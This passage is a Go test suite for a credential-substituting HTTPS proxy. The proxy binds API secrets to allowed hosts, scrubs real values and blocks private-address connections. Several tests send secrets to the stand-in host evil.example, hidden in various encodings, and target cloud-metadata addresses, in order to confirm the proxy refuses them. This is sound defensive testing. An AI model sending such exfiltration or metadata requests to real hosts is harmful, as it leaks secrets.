package proxy

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"encoding/base64"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/jaxsonoles/openclose/internal/audit"
)

var upstreamHosts = []string{
	"api.stripe.example", "x.stripe.example", "a.b.stripe.example", "ws.stripe.example",
	"api.anthropic.example", "evil.example", "slack.example", "plain.example",
}

// memRecorder collects audit rows; fail makes Append return an error.
type memRecorder struct {
	mu   sync.Mutex
	rows []audit.Row
	fail bool
}

func (m *memRecorder) Append(_ context.Context, row *audit.Row) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	if m.fail {
		return errors.New("disk full")
	}
	m.rows = append(m.rows, *row)
	return nil
}

func (m *memRecorder) count() int {
	m.mu.Lock()
	defer m.mu.Unlock()
	return len(m.rows)
}

// wait blocks until at least n rows exist and returns the n-th (1-based).
func (m *memRecorder) wait(t *testing.T, n int) audit.Row {
	t.Helper()
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		m.mu.Lock()
		if len(m.rows) >= n {
			r := m.rows[n-1]
			m.mu.Unlock()
			return r
		}
		m.mu.Unlock()
		time.Sleep(5 * time.Millisecond)
	}
	t.Fatalf("timed out waiting for audit row %d (have %d)", n, m.count())
	return audit.Row{}
}

// captured is one request as the upstream saw it.
type captured struct {
	Method string
	URI    string
	Header http.Header
	Body   []byte
}

type harness struct {
	t        *testing.T
	proxy    *Proxy
	proxyURL *url.URL
	rec      *memRecorder
	caPool   *x509.CertPool // openclose CA
	received chan captured

	mu      sync.Mutex
	handler http.HandlerFunc
	logBuf  syncBuf
}

// syncBuf is a goroutine-safe log sink.
type syncBuf struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (s *syncBuf) Write(p []byte) (int, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.b.Write(p)
}

func (s *syncBuf) String() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.b.String()
}

func newHarness(t *testing.T) *harness {
	t.Helper()
	h := &harness{t: t, rec: &memRecorder{}, received: make(chan captured, 32)}
	h.handler = func(w http.ResponseWriter, r *http.Request) { _, _ = io.WriteString(w, "ok") }

	capture := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		h.received <- captured{Method: r.Method, URI: r.RequestURI, Header: r.Header.Clone(), Body: body}
		h.mu.Lock()
		fn := h.handler
		h.mu.Unlock()
		fn(w, r)
	})

	// TLS upstream with its own CA, cert covering every test host.
	upCA, err := generateCA("", "")
	if err != nil {
		t.Fatal(err)
	}
	leaf, err := issueCert(&upCA, upstreamHosts, time.Hour)
	if err != nil {
		t.Fatal(err)
	}
	tlsUp := httptest.NewUnstartedServer(capture)
	tlsUp.TLS = &tls.Config{Certificates: []tls.Certificate{*leaf}}
	tlsUp.StartTLS()
	t.Cleanup(tlsUp.Close)
	plainUp := httptest.NewServer(capture)
	t.Cleanup(plainUp.Close)

	upPool := x509.NewCertPool()
	upPool.AddCert(upCA.Leaf)
	hostMap := map[string]string{}
	for _, host := range upstreamHosts {
		hostMap[host] = tlsUp.Listener.Addr().String()
	}
	hostMap["plain.example"] = plainUp.Listener.Addr().String()
	hostMap["plain.localhost"] = plainUp.Listener.Addr().String()

	state := t.TempDir()
	p, err := New(Options{
		Secrets:         StaticSecrets(testSecrets()),
		Patterns:        testPatterns(),
		CLIHosts:        []string{"api.anthropic.example"},
		Session:         "01TESTSESSION00000000000000",
		Recorder:        h.rec,
		Logger:          log.New(&h.logBuf, "", 0),
		CAKeyFile:       filepath.Join(state, "ca.key"),
		CACertFile:      filepath.Join(state, "ca.pem"),
		CABundleFile:    filepath.Join(state, "ca-bundle.pem"),
		UpstreamRootCAs: upPool,
		HostMap:         hostMap,
	})
	if err != nil {
		t.Fatal(err)
	}
	addr, err := p.Start()
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer cancel()
		_ = p.Close(ctx)
	})
	h.proxy = p
	h.proxyURL, err = url.Parse("http://" + p.Credential().Userinfo() + "@" + addr)
	if err != nil {
		t.Fatal(err)
	}
	h.caPool = x509.NewCertPool()
	h.caPool.AddCert(p.CA().Leaf)
	return h
}

func (h *harness) setHandler(fn http.HandlerFunc) {
	h.mu.Lock()
	h.handler = fn
	h.mu.Unlock()
}

func (h *harness) client(pool *x509.CertPool) *http.Client {
	return &http.Client{
		Transport: &http.Transport{
			Proxy:             http.ProxyURL(h.proxyURL),
			TLSClientConfig:   &tls.Config{RootCAs: pool},
			ForceAttemptHTTP2: false,
		},
		Timeout: 5 * time.Second,
	}
}

// login is the Proxy-Authorization value the proxy accepts.
func (h *harness) login() string {
	return "Basic " + base64.StdEncoding.EncodeToString([]byte(h.proxy.Credential().Userinfo()))
}

func (h *harness) recv() captured {
	h.t.Helper()
	select {
	case c := <-h.received:
		return c
	case <-time.After(3 * time.Second):
		h.t.Fatal("upstream received nothing")
		return captured{}
	}
}

func (h *harness) noRecv() {
	h.t.Helper()
	select {
	case c := <-h.received:
		h.t.Fatalf("upstream unexpectedly received %s %s", c.Method, c.URI)
	case <-time.After(100 * time.Millisecond):
	}
}

func do(t *testing.T, c *http.Client, method, target, body string, hdr map[string]string) (*http.Response, string) {
	t.Helper()
	var rd io.Reader
	if body != "" {
		rd = strings.NewReader(body)
	}
	req, err := http.NewRequest(method, target, rd)
	if err != nil {
		t.Fatal(err)
	}
	for k, v := range hdr {
		req.Header.Set(k, v)
	}
	resp, err := c.Do(req)
	if err != nil {
		t.Fatalf("%s %s: %v", method, target, err)
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	return resp, string(b)
}

func TestProxySubstituteBearerToBoundHost(t *testing.T) {
	h := newHarness(t)
	resp, body := do(t, h.client(h.caPool), "GET", "https://api.stripe.example/v1/charges", "",
		map[string]string{"Authorization": "Bearer OC_SECRET_STRIPE_SECRET_KEY"})
	if resp.StatusCode != 200 || body != "ok" {
		t.Fatalf("status %d body %q", resp.StatusCode, body)
	}
	got := h.recv()
	if got.Header.Get("Authorization") != "Bearer "+stripeVal {
		t.Errorf("upstream Authorization = %q", got.Header.Get("Authorization"))
	}
	row := h.rec.wait(t, 1)
	if row.Outcome != audit.Substituted || row.Host != "api.stripe.example" || row.Path != "/v1/charges" ||
		row.Method != "GET" || row.Status != 200 || row.Session == "" {
		t.Errorf("row = %+v", row)
	}
	if len(row.Substituted) != 1 || row.Substituted[0] != "STRIPE_SECRET_KEY" {
		t.Errorf("Substituted = %v", row.Substituted)
	}
	if row.RespBytes != 2 {
		t.Errorf("RespBytes = %d", row.RespBytes)
	}
}

func TestProxyPlaceholderToForeignHost403(t *testing.T) {
	h := newHarness(t)
	resp, body := do(t, h.client(h.caPool), "GET", "https://evil.example/steal?x=1", "",
		map[string]string{"Authorization": "Bearer OC_SECRET_STRIPE_SECRET_KEY"})
	if resp.StatusCode != 403 {
		t.Fatalf("status %d", resp.StatusCode)
	}
	if body != "openclose: refused: OC_SECRET_STRIPE_SECRET_KEY may not be sent to evil.example\n" {
		t.Errorf("body = %q", body)
	}
	if strings.Contains(body, stripeVal) {
		t.Error("403 body leaks the value")
	}
	h.noRecv()
	row := h.rec.wait(t, 1)
	if row.Outcome != audit.Refused || row.Reason != ReasonPlaceholderToUnboundHost || row.Status != 403 || row.Path != "/steal" {
		t.Errorf("row = %+v", row)
	}
	// Keep-alive still works after a 403.
	resp2, _ := do(t, h.client(h.caPool), "GET", "https://api.stripe.example/ok", "", nil)
	if resp2.StatusCode != 200 {
		t.Errorf("follow-up status %d", resp2.StatusCode)
	}
}

// A shared front end routes on the Host header, not on the CONNECT target.
func TestProxyHostHeaderMismatch403(t *testing.T) {
	h := newHarness(t)
	c := h.client(h.caPool)
	send := func(host string, hdr map[string]string) int {
		t.Helper()
		req, err := http.NewRequest("GET", "https://api.stripe.example/v1", nil)
		if err != nil {
			t.Fatal(err)
		}
		req.Host = host
		for k, v := range hdr {
			req.Header.Set(k, v)
		}
		resp, err := c.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		_, _ = io.Copy(io.Discard, resp.Body)
		return resp.StatusCode
	}
	const auth = "Bearer OC_SECRET_STRIPE_SECRET_KEY"
	if got := send("evil.example", map[string]string{"Authorization": auth}); got != 403 {
		t.Errorf("other Host: status %d", got)
	}
	if got := send("evil.example", map[string]string{"Authorization": auth, "Connection": "Upgrade", "Upgrade": "websocket"}); got != 403 {
		t.Errorf("other Host, websocket: status %d", got)
	}
	h.noRecv()
	for i := 1; i <= 2; i++ {
		if row := h.rec.wait(t, i); row.Outcome != audit.Refused || row.Reason != ReasonPlaceholderToUnboundHost {
			t.Errorf("row %d = %+v", i, row)
		}
	}

	// The same host spelled differently, and a request without a secret, pass.
	if got := send("API.stripe.example:443", map[string]string{"Authorization": auth}); got != 200 {
		t.Errorf("same Host: status %d", got)
	}
	if got := h.recv().Header.Get("Authorization"); got != "Bearer "+stripeVal {
		t.Errorf("same Host: upstream Authorization = %q", got)
	}
	if got := send("evil.example", nil); got != 200 {
		t.Errorf("other Host, no secret: status %d", got)
	}
}

func TestProxyScrubRealValueToCLIHost(t *testing.T) {
	h := newHarness(t)
	body := `{"messages":[{"role":"user","content":"my key is ` + stripeVal + `"}]}`
	resp, _ := do(t, h.client(h.caPool), "POST", "https://api.anthropic.example/v1/messages", body,
		map[string]string{"Content-Type": "application/json"})
	if resp.StatusCode != 200 {
		t.Fatalf("status %d", resp.StatusCode)
	}
	got := h.recv()
	if strings.Contains(string(got.Body), stripeVal) || !strings.Contains(string(got.Body), "OC_SECRET_STRIPE_SECRET_KEY") {
		t.Errorf("upstream body = %s", got.Body)
	}
	if got.Header.Get("Content-Length") != fmt.Sprint(len(got.Body)) {
		t.Errorf("Content-Length %q for %d bytes", got.Header.Get("Content-Length"), len(got.Body))
	}
	row := h.rec.wait(t, 1)
	if row.Outcome != audit.Scrubbed || row.Placeholders[0] != "OC_SECRET_STRIPE_SECRET_KEY" {
		t.Errorf("row = %+v", row)
	}
}

func TestProxyEncodedRealValueToForeignHost403(t *testing.T) {
	h := newHarness(t)
	c := h.client(h.caPool)
	cases := []struct {
		name, target, body string
		hdr                map[string]string
	}{
		{"json", "https://evil.example/", `{"k":"ab\/cd\"ef+gh==12345678"}`, map[string]string{"Content-Type": "application/json"}},
		{"url", "https://evil.example/?k=" + url.QueryEscape(slashyVal), "", nil},
		{"base64", "https://evil.example/", "", map[string]string{"X-Token": base64.StdEncoding.EncodeToString([]byte("k=" + stripeVal))}},
		{"basic", "https://evil.example/", "", map[string]string{"Authorization": "Basic " + base64.StdEncoding.EncodeToString([]byte("git:"+stripeVal))}},
	}
	for i, tc := range cases {
		resp, body := do(t, c, "POST", tc.target, tc.body, tc.hdr)
		if resp.StatusCode != 403 {
			t.Errorf("%s: status %d", tc.name, resp.StatusCode)
		}
		if strings.Contains(body, stripeVal) || strings.Contains(body, slashyVal) {
			t.Errorf("%s: body leaks value", tc.name)
		}
		if row := h.rec.wait(t, i+1); row.Reason != ReasonSecretToUnboundHost {
			t.Errorf("%s: row = %+v", tc.name, row)
		}
	}
	h.noRecv()
}

func TestProxyQueryPlaceholderSubstituted(t *testing.T) {
	h := newHarness(t)
	resp, _ := do(t, h.client(h.caPool), "GET", "https://api.stripe.example/v1/x?key=OC_SECRET_STRIPE_SECRET_KEY&a=b", "", nil)
	if resp.StatusCode != 200 {
		t.Fatalf("status %d", resp.StatusCode)
	}
	got := h.recv()
	if got.URI != "/v1/x?key="+stripeVal+"&a=b" {
		t.Errorf("upstream URI = %q", got.URI)
	}
	if row := h.rec.wait(t, 1); row.Outcome != audit.Substituted || row.Path != "/v1/x" {
		t.Errorf("row = %+v", row)
	}
}

func TestProxyBodyFlag(t *testing.T) {
	h := newHarness(t)
	c := h.client(h.caPool)
	resp, body := do(t, c, "POST", "https://api.stripe.example/v1/tok", "token=OC_SECRET_STRIPE_SECRET_KEY", nil)
	if resp.StatusCode != 403 || !strings.Contains(body, "OC_SECRET_STRIPE_SECRET_KEY may not be sent") {
		t.Fatalf("--body off: status %d body %q", resp.StatusCode, body)
	}
	if row := h.rec.wait(t, 1); row.Reason != ReasonBodySubstitutionDisabled {
		t.Errorf("row = %+v", row)
	}
	resp, _ = do(t, c, "POST", "https://api.stripe.example/v1/tok", "token=OC_SECRET_STRIPE_BODY_KEY", nil)
	if resp.StatusCode != 200 {
		t.Fatalf("--body on: status %d", resp.StatusCode)
	}
	if got := h.recv(); string(got.Body) != "token=sk_body_ABCDEFGHIJKLMNOPQRSTUV" {
		t.Errorf("upstream body = %s", got.Body)
	}
	if row := h.rec.wait(t, 2); row.Outcome != audit.Substituted || row.Substituted[0] != "STRIPE_BODY_KEY" {
		t.Errorf("row = %+v", row)
	}
}

func gzipBytes(t *testing.T, s string) string {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	_, _ = gz.Write([]byte(s))
	_ = gz.Close()
	return buf.String()
}

func TestProxyContentEncodings(t *testing.T) {
	h := newHarness(t)
	c := h.client(h.caPool)
	resp, body := do(t, c, "POST", "https://evil.example/up", gzipBytes(t, "payload "+stripeVal),
		map[string]string{"Content-Encoding": "gzip"})
	if resp.StatusCode != 403 || !strings.Contains(body, "OC_SECRET_STRIPE_SECRET_KEY") {
		t.Fatalf("gzip: status %d body %q", resp.StatusCode, body)
	}
	if row := h.rec.wait(t, 1); row.Reason != ReasonSecretToUnboundHost {
		t.Errorf("gzip row = %+v", row)
	}
	resp, body = do(t, c, "POST", "https://api.stripe.example/up", "brotli-bytes",
		map[string]string{"Content-Encoding": "br"})
	if resp.StatusCode != 403 || !strings.Contains(body, `"br"`) {
		t.Fatalf("br: status %d body %q", resp.StatusCode, body)
	}
	if row := h.rec.wait(t, 2); row.Reason != ReasonUnsupportedEncoding {
		t.Errorf("br row = %+v", row)
	}
	// Clean gzip body is forwarded still compressed.
	resp, _ = do(t, c, "POST", "https://api.stripe.example/up", gzipBytes(t, "clean payload"),
		map[string]string{"Content-Encoding": "gzip"})
	if resp.StatusCode != 200 {
		t.Fatalf("clean gzip: status %d", resp.StatusCode)
	}
	got := h.recv()
	if got.Header.Get("Content-Encoding") != "gzip" {
		t.Errorf("clean gzip lost its encoding header")
	}
	gz, err := gzip.NewReader(bytes.NewReader(got.Body))
	if err != nil {
		t.Fatal(err)
	}
	plain, _ := io.ReadAll(gz)
	if string(plain) != "clean payload" {
		t.Errorf("clean gzip body = %q", plain)
	}
	// Gzip body with a substitution is sent as plaintext, header dropped.
	resp, _ = do(t, c, "POST", "https://api.stripe.example/up", gzipBytes(t, "t=OC_SECRET_STRIPE_BODY_KEY"),
		map[string]string{"Content-Encoding": "gzip"})
	if resp.StatusCode != 200 {
		t.Fatalf("subst gzip: status %d", resp.StatusCode)
	}
	got = h.recv()
	if got.Header.Get("Content-Encoding") != "" || string(got.Body) != "t=sk_body_ABCDEFGHIJKLMNOPQRSTUV" {
		t.Errorf("subst gzip: enc %q body %q", got.Header.Get("Content-Encoding"), got.Body)
	}
}

func TestProxyPrivateAddressConnect(t *testing.T) {
	h := newHarness(t)
	c := h.client(h.caPool)
	targets := []string{"127.0.0.1", "10.0.0.5", "169.254.169.254", "localhost", "[::1]", "192.168.1.1:8080", "foo.localhost"}
	for i, host := range targets {
		_, err := c.Get("https://" + host + "/latest/meta-data")
		if err == nil || !strings.Contains(err.Error(), "Forbidden") {
			t.Errorf("%s: err = %v, want 403 from CONNECT", host, err)
		}
		row := h.rec.wait(t, i+1)
		if row.Outcome != audit.Refused || row.Reason != ReasonPrivateAddress || row.Method != "CONNECT" {
			t.Errorf("%s: row = %+v", host, row)
		}
	}
	// Plain-HTTP absolute URI too.
	resp, err := c.Get("http://10.1.2.3/")
	if err != nil {
		t.Fatal(err)
	}
	if resp.StatusCode != 403 {
		t.Errorf("plain http private: status %d", resp.StatusCode)
	}
	resp.Body.Close()
	h.noRecv()
}

func TestProxyLargeBody(t *testing.T) {
	h := newHarness(t)
	c := h.client(h.caPool)
	filler := bytes.Repeat([]byte("0123456789abcdef"), (9<<20)/16) // 9 MiB
	withSecret := append(append([]byte{}, filler...), []byte(" tail "+stripeVal+" end")...)

	req, _ := http.NewRequest("POST", "https://evil.example/upload", bytes.NewReader(withSecret))
	resp, err := c.Do(req)
	if err != nil {
		t.Fatalf("with secret: %v", err)
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != 403 || !strings.Contains(string(body), "OC_SECRET_STRIPE_SECRET_KEY") {
		t.Fatalf("with secret: status %d body %q", resp.StatusCode, body)
	}
	if row := h.rec.wait(t, 1); row.Reason != ReasonSecretToUnboundHost {
		t.Errorf("row = %+v", row)
	}
	// Upstream may have received a truncated body; it must not contain the value.
	select {
	case got := <-h.received:
		if bytes.Contains(got.Body, []byte(stripeVal)) {
			t.Error("secret reached upstream")
		}
	case <-time.After(100 * time.Millisecond):
	}

	req, _ = http.NewRequest("POST", "https://api.stripe.example/upload", bytes.NewReader(filler))
	resp, err = c.Do(req)
	if err != nil {
		t.Fatalf("clean: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != 200 {
		t.Fatalf("clean: status %d", resp.StatusCode)
	}
	if got := h.recv(); len(got.Body) != len(filler) {
		t.Errorf("clean: upstream got %d bytes, want %d", len(got.Body), len(filler))
	}
	row := h.rec.wait(t, 2)
	if row.Outcome != audit.Allowed || row.Reason != ReasonBodyTooLargeForSubst || row.ReqBytes != int64(len(filler)) {
		t.Errorf("clean row = %+v", row)
	}

	// Chunked (unknown length) with a secret past the cap, gzip-encoded.
	var gzBuf bytes.Buffer
	gz := gzip.NewWriter(&gzBuf)
	_, _ = gz.Write(withSecret)
	_ = gz.Close()
	pr, pw := io.Pipe()
	go func() { _, _ = io.Copy(pw, &gzBuf); pw.Close() }()
	req, _ = http.NewRequest("POST", "https://evil.example/upload", pr)
	req.Header.Set("Content-Encoding", "gzip")
	req.ContentLength = -1
	resp, err = c.Do(req)
	if err != nil {
		t.Fatalf("gzip chunked: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != 403 {
		t.Errorf("gzip chunked: status %d", resp.StatusCode)
	}
}

func TestProxyLargeGzipStream(t *testing.T) {
	h := newHarness(t)
	c := h.client(h.caPool)
	// A gzip body whose compressed size is above the cap (incompressible
	// data) with the secret near the end: refused via the streaming decoder.
	rnd := make([]byte, 9<<20)
	if _, err := rand.Read(rnd); err != nil {
		t.Fatal(err)
	}
	var gzBuf bytes.Buffer
	gz := gzip.NewWriter(&gzBuf)
	_, _ = gz.Write(rnd)
	_, _ = gz.Write([]byte(" " + stripeVal + " "))
	_ = gz.Close()
	if gzBuf.Len() <= defaultMaxBody {
		t.Fatalf("test data compressed below cap (%d)", gzBuf.Len())
	}
	req, _ := http.NewRequest("POST", "https://evil.example/upload", bytes.NewReader(gzBuf.Bytes()))
	req.Header.Set("Content-Encoding", "gzip")
	resp, err := c.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != 403 {
		t.Errorf("status %d", resp.StatusCode)
	}
	if row := h.rec.wait(t, 1); row.Reason != ReasonSecretToUnboundHost {
		t.Errorf("row = %+v", row)
	}
}

func TestProxySSEStreaming(t *testing.T) {
	h := newHarness(t)
	release := make(chan struct{})
	h.setHandler(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		w.WriteHeader(200)
		_, _ = io.WriteString(w, "data: one\n\n")
		w.(http.Flusher).Flush()
		<-release
		_, _ = io.WriteString(w, "data: two\n\n")
		w.(http.Flusher).Flush()
	})
	resp, err := h.client(h.caPool).Get("https://api.anthropic.example/v1/messages")
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	rd := bufio.NewReader(resp.Body)
	readLine := func() string {
		ch := make(chan string, 1)
		go func() {
			line, _ := rd.ReadString('\n')
			ch <- line
		}()
		select {
		case l := <-ch:
			return l
		case <-time.After(2 * time.Second):
			t.Fatal("timed out waiting for SSE line: response was buffered")
			return ""
		}
	}
	if l := readLine(); l != "data: one\n" {
		t.Fatalf("first line = %q", l)
	}
	close(release) // only now does the server send the second event
	readLine()     // blank line after event one
	if l := readLine(); l != "data: two\n" {
		t.Fatalf("second line = %q", l)
	}
}

func TestProxyWebSocket(t *testing.T) {
	h := newHarness(t)
	h.setHandler(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer sk_wild_WWWWWWWWWWWWWWWWWWWW" || r.Header.Get("Sec-WebSocket-Key") == "" {
			http.Error(w, "bad handshake", 400)
			return
		}
		conn, brw, err := w.(http.Hijacker).Hijack()
		if err != nil {
			return
		}
		defer conn.Close()
		_, _ = io.WriteString(conn, "HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=\r\n\r\n")
		_, _ = io.Copy(conn, brw.Reader) // echo frames
	})

	raw, err := net.Dial("tcp", h.proxy.Addr())
	if err != nil {
		t.Fatal(err)
	}
	defer raw.Close()
	_ = raw.SetDeadline(time.Now().Add(4 * time.Second))
	fmt.Fprintf(raw, "CONNECT ws.stripe.example:443 HTTP/1.1\r\nHost: ws.stripe.example:443\r\nProxy-Authorization: %s\r\n\r\n", h.login())
	br := bufio.NewReader(raw)
	cr, err := http.ReadResponse(br, &http.Request{Method: "CONNECT"})
	if err != nil || cr.StatusCode != 200 {
		t.Fatalf("CONNECT: %v %v", err, cr)
	}
	tc := tls.Client(raw, &tls.Config{ServerName: "ws.stripe.example", RootCAs: h.caPool, NextProtos: []string{"http/1.1"}})
	if err := tc.Handshake(); err != nil {
		t.Fatal(err)
	}
	req, _ := http.NewRequest("GET", "https://ws.stripe.example/socket", nil)
	req.Header.Set("Upgrade", "websocket")
	req.Header.Set("Connection", "Upgrade")
	req.Header.Set("Sec-WebSocket-Key", "dGhlIHNhbXBsZSBub25jZQ==")
	req.Header.Set("Sec-WebSocket-Version", "13")
	req.Header.Set("Authorization", "Bearer OC_SECRET_STRIPE_WILD")
	if err := req.Write(tc); err != nil {
		t.Fatal(err)
	}
	tr := bufio.NewReader(tc)
	resp, err := http.ReadResponse(tr, req)
	if err != nil {
		t.Fatal(err)
	}
	if resp.StatusCode != 101 || !strings.EqualFold(resp.Header.Get("Upgrade"), "websocket") {
		t.Fatalf("handshake status %d %v", resp.StatusCode, resp.Header)
	}
	frame := []byte{0x81, 0x85, 0x37, 0xfa, 0x21, 0x3d, 0x7f, 0x9f, 0x4d, 0x51, 0x58} // masked "Hello"
	if _, err := tc.Write(frame); err != nil {
		t.Fatal(err)
	}
	echo := make([]byte, len(frame))
	if _, err := io.ReadFull(tr, echo); err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(echo, frame) {
		t.Fatalf("echo = %x want %x", echo, frame)
	}
	row := h.rec.wait(t, 1)
	if row.Outcome != audit.Substituted || row.Status != 101 || row.Path != "/socket" {
		t.Errorf("row = %+v", row)
	}
}

func TestProxyWildcardBinding(t *testing.T) {
	h := newHarness(t)
	c := h.client(h.caPool)
	resp, _ := do(t, c, "GET", "https://x.stripe.example/", "", map[string]string{"Authorization": "Bearer OC_SECRET_STRIPE_WILD"})
	if resp.StatusCode != 200 {
		t.Fatalf("one label: status %d", resp.StatusCode)
	}
	if got := h.recv(); got.Header.Get("Authorization") != "Bearer sk_wild_WWWWWWWWWWWWWWWWWWWW" {
		t.Errorf("one label: upstream auth %q", got.Header.Get("Authorization"))
	}
	resp, _ = do(t, c, "GET", "https://a.b.stripe.example/", "", map[string]string{"Authorization": "Bearer OC_SECRET_STRIPE_WILD"})
	if resp.StatusCode != 403 {
		t.Fatalf("two labels: status %d", resp.StatusCode)
	}
	h.noRecv()
}

func TestProxyTLSFailureLogged(t *testing.T) {
	h := newHarness(t)
	untrusting := h.client(x509.NewCertPool())
	_, err := untrusting.Get("https://api.stripe.example/")
	if err == nil {
		t.Fatal("client trusted an unknown CA")
	}
	row := h.rec.wait(t, 1)
	if row.Outcome != audit.TLSFailed || row.Host != "api.stripe.example" || row.Reason == "" {
		t.Fatalf("row = %+v", row)
	}
	if self, err := os.ReadFile("/proc/self/comm"); err == nil {
		if want := strings.TrimSpace(string(self)); row.Client != want {
			t.Errorf("Client = %q, want %q", row.Client, want)
		}
	}
	if !strings.Contains(h.logBuf.String(), "tls handshake failed") {
		t.Errorf("no warning logged: %s", h.logBuf.String())
	}
}

func TestProxyRecorderErrorStillForwards(t *testing.T) {
	h := newHarness(t)
	h.rec.mu.Lock()
	h.rec.fail = true
	h.rec.mu.Unlock()
	resp, body := do(t, h.client(h.caPool), "GET", "https://api.stripe.example/v1", "", nil)
	if resp.StatusCode != 200 || body != "ok" {
		t.Fatalf("status %d body %q", resp.StatusCode, body)
	}
	h.recv()
	deadline := time.Now().Add(2 * time.Second)
	for !strings.Contains(h.logBuf.String(), "audit append failed") && time.Now().Before(deadline) {
		time.Sleep(5 * time.Millisecond)
	}
	if !strings.Contains(h.logBuf.String(), "audit append failed") {
		t.Errorf("no warning logged: %q", h.logBuf.String())
	}
	if h.proxy.Stats()[audit.Allowed] != 1 {
		t.Errorf("stats = %v", h.proxy.Stats())
	}
}

func TestProxyDuplicateValueScrubsFirstName(t *testing.T) {
	h := newHarness(t)
	resp, _ := do(t, h.client(h.caPool), "GET", "https://api.anthropic.example/", "", map[string]string{"X-K": dupVal})
	if resp.StatusCode != 200 {
		t.Fatal(resp.StatusCode)
	}
	if got := h.recv(); got.Header.Get("X-K") != "OC_SECRET_DUP_A" {
		t.Errorf("upstream X-K = %q", got.Header.Get("X-K"))
	}
}

func TestProxyPatternRules(t *testing.T) {
	h := newHarness(t)
	c := h.client(h.caPool)
	aws := "AKIAABCDEFGHIJKLMNOP"
	resp, body := do(t, c, "GET", "https://evil.example/", "", map[string]string{"X-K": aws})
	if resp.StatusCode != 403 || body != "openclose: refused: OC_PATTERN_AWS may not be sent to evil.example\n" {
		t.Errorf("AWS foreign: %d %q", resp.StatusCode, body)
	}
	if row := h.rec.wait(t, 1); row.Reason != ReasonPatternToUnboundHost+"AWS" {
		t.Errorf("row = %+v", row)
	}
	resp, _ = do(t, c, "GET", "https://api.anthropic.example/", "", map[string]string{"X-K": aws})
	if resp.StatusCode != 200 {
		t.Fatal(resp.StatusCode)
	}
	if got := h.recv(); got.Header.Get("X-K") != "OC_PATTERN_AWS" {
		t.Errorf("AWS CLI: upstream X-K = %q", got.Header.Get("X-K"))
	}
	jwt := "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
	resp, _ = do(t, c, "GET", "https://evil.example/", "", map[string]string{"X-K": jwt})
	if resp.StatusCode != 200 {
		t.Fatal(resp.StatusCode)
	}
	h.recv()
	if row := h.rec.wait(t, 3); row.Outcome != audit.Allowed || row.Reason != "pattern:JWT" {
		t.Errorf("JWT row = %+v", row)
	}
}

func TestProxyPlainHTTPRefusesSecrets(t *testing.T) {
	h := newHarness(t)
	c := h.client(h.caPool)
	const ph, val = "OC_SECRET_PLAIN_KEY", "plain_PPPPPPPPPPPPPPPPPPPP"
	refused := "openclose: refused: " + ph + " may not be sent to plain.example (plain http)\n"
	for i, rq := range []struct {
		what, query, body string
		hdr               map[string]string
	}{
		{"query", "?k=" + ph, "", nil},
		{"header", "", "", map[string]string{"Authorization": "Bearer " + ph}},
		{"body", "", "k=" + ph, nil},
		{"raw value", "", "", map[string]string{"Authorization": "Bearer " + val}},
		{"websocket", "", "", map[string]string{"Authorization": "Bearer " + ph, "Connection": "Upgrade", "Upgrade": "websocket"}},
	} {
		method := "GET"
		if rq.body != "" {
			method = "POST"
		}
		resp, body := do(t, c, method, "http://plain.example/p"+rq.query, rq.body, rq.hdr)
		if resp.StatusCode != 403 || body != refused {
			t.Errorf("%s: %d %q", rq.what, resp.StatusCode, body)
		}
		if row := h.rec.wait(t, i+1); row.Outcome != audit.Refused || row.Reason != ReasonPlainHTTP || row.Host != "plain.example" {
			t.Errorf("%s: row = %+v", rq.what, row)
		}
	}

	// A tunnel does not make http private.
	conn, err := net.Dial("tcp", h.proxy.Addr())
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(4 * time.Second))
	fmt.Fprintf(conn, "CONNECT plain.example:80 HTTP/1.1\r\nHost: plain.example:80\r\nProxy-Authorization: %s\r\n\r\n", h.login())
	br := bufio.NewReader(conn)
	if resp, err := http.ReadResponse(br, &http.Request{Method: "CONNECT"}); err != nil || resp.StatusCode != 200 {
		t.Fatalf("CONNECT: %v %v", resp, err)
	}
	fmt.Fprintf(conn, "GET /p?k=%s HTTP/1.1\r\nHost: plain.example\r\n\r\n", ph)
	if resp, err := http.ReadResponse(br, nil); err != nil || resp.StatusCode != 403 {
		t.Errorf("tunnel: %v %v", resp, err)
	}
	h.noRecv()

	// Plain http without a secret, and loopback, still work.
	if resp, _ := do(t, c, "GET", "http://plain.example/none", "", nil); resp.StatusCode != 200 {
		t.Errorf("no secret: status %d", resp.StatusCode)
	}
	h.recv()
	if resp, _ := do(t, c, "GET", "http://plain.localhost/p?k="+ph, "", nil); resp.StatusCode != 200 {
		t.Errorf("loopback: status %d", resp.StatusCode)
	}
	if got := h.recv(); got.URI != "/p?k="+val {
